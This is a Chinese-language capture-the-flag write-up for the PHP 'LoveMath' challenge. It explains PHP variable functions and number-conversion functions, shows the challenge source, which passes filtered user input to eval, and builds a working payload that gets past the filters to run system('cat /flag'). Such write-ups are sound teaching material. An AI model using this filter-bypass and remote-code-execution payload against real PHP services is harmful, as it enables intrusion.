---
title: "LoveMath Writeup"
date: 2021-10-30T15:23:32+00:00
draft: false
tags: ["CTF"]
description: "LoveMath"
---

# LoveMath-writeup

## 前置知识

### 可变函数

PHP 支持可变函数的概念。这意味着如果一个变量名后有圆括号，PHP 将寻找与变量的值同名的函数，并且尝试执行它。可变函数可以用来实现包括回调函数，函数表在内的一些用途。

可变函数不能用于例如 echo，print，unset()，isset()，empty()，include，require 以及类似的语言结构。需要使用自己的包装函数来将这些结构用作可变函数。

### 例子

```php
<?php
function foo() {
    echo "In foo()<br />\n";
}

function bar($arg = '')
{
    echo "In bar(); argument was '$arg'.<br />\n";
}

// 使用 echo 的包装函数
function echoit($string)
{
    echo $string;
}

$func = 'foo';
$func();        // This calls foo()

$func = 'bar';
$func('test');  // This calls bar()

$func = 'echoit';
$func('test');  // This calls echoit()
?>
```

这意味着在特定情况下，一次传参的过程中，可以通过`?a=($_GET[b])($_GET[c])`来执行系统函数，例如：`?a=($_GET['b'])($_GET['c']);b=system&c=cat /flag`

​此时，只会对参数a进行检查

当\[\]被过滤时，可用{}代替

`base_convert()`函数：在任意进制之间转换数字

语法

`base_convert(number,frombase,tobase)` 其中，number为原始值，frombase为原进制，tobase为目标进制，支持2-36进制

decbin(),dechex(),decoct()等函数，均为进制转换函数

了解一些php内置的一些math函数，例如上述函数

hex2bin()函数，将十六进制字符串转换为二进制字符串，可用于做出字符

## 题解

### 题目源码

```php
<?php
error_reporting(0);
//听说你很喜欢数学，不知道你是否爱它胜过爱flag
if(!isset($_GET['c'])){
    show_source(__FILE__);
}else{
    //例子 c=20-1
    $content = $_GET['c'];
    if (strlen($content) >= 80) {
        die("太长了不会算");
    }
    $blacklist = [' ', '\t', '\r', '\n','\'', '"', '`', '\[', '\]'];
    foreach ($blacklist as $blackitem) {
        if (preg_match('/' . $blackitem . '/m', $content)) {
            die("请不要输入奇奇怪怪的字符");
        }
    }
    //常用数学函数http://www.w3school.com.cn/php/php_ref_math.asp
    $whitelist = ['abs', 'acos', 'acosh', 'asin', 'asinh', 'atan2', 'atan', 'atanh', 'base_convert', 'bindec', 'ceil', 'cos', 'cosh', 'decbin', 'dechex', 'decoct', 'deg2rad', 'exp', 'expm1', 'floor', 'fmod', 'getrandmax', 'hexdec', 'hypot', 'is_finite', 'is_infinite', 'is_nan', 'lcg_value', 'log10', 'log1p', 'log', 'max', 'min', 'mt_getrandmax', 'mt_rand', 'mt_srand', 'octdec', 'pi', 'pow', 'rad2deg', 'rand', 'round', 'sin', 'sinh', 'sqrt', 'srand', 'tan', 'tanh'];
    preg_match_all('/[a-zA-Z_\x7f-\xff][a-zA-Z_0-9\x7f-\xff]*/', $content, $used_funcs);  
    foreach ($used_funcs[0] as $func) {
        if (!in_array($func, $whitelist)) {
            die("请不要输入奇奇怪怪的函数");
        }
    }
    //帮你算出答案
    eval('echo '.$content.';');
}
```

观察一下原题

需要绕过三处，传参长度不超过80，绕过`$blacklist`，只使用`$whitelist`中的字段

理想状态下，构造`?c=system('cat /flag')`但是空格已经被过滤，考虑上文中的`?c=$_GET['a']($_GET['b']);a=system&b=cat /flag`

单引号和双引号被过滤，不使用也可以执行，同时，\[\]可以用{}代替

在对参数的检查中，只检查变量c，利用已有函数构建payload

利用hex2bin函数将数字转为字符串

首先，构造hex2bin函数

```php
base_convert(37907361743,36,10)
```

接着，构建_GET字段

```php
base_convert(37907361743,36,10)(dechex(1598506324))
```

构建完整payload

```php
?c=$pi=base_convert(37907361743,10,36)(dechex(1598506324));$$pi{pow}($$pi{log})&pow=system&log=cat /flag
```
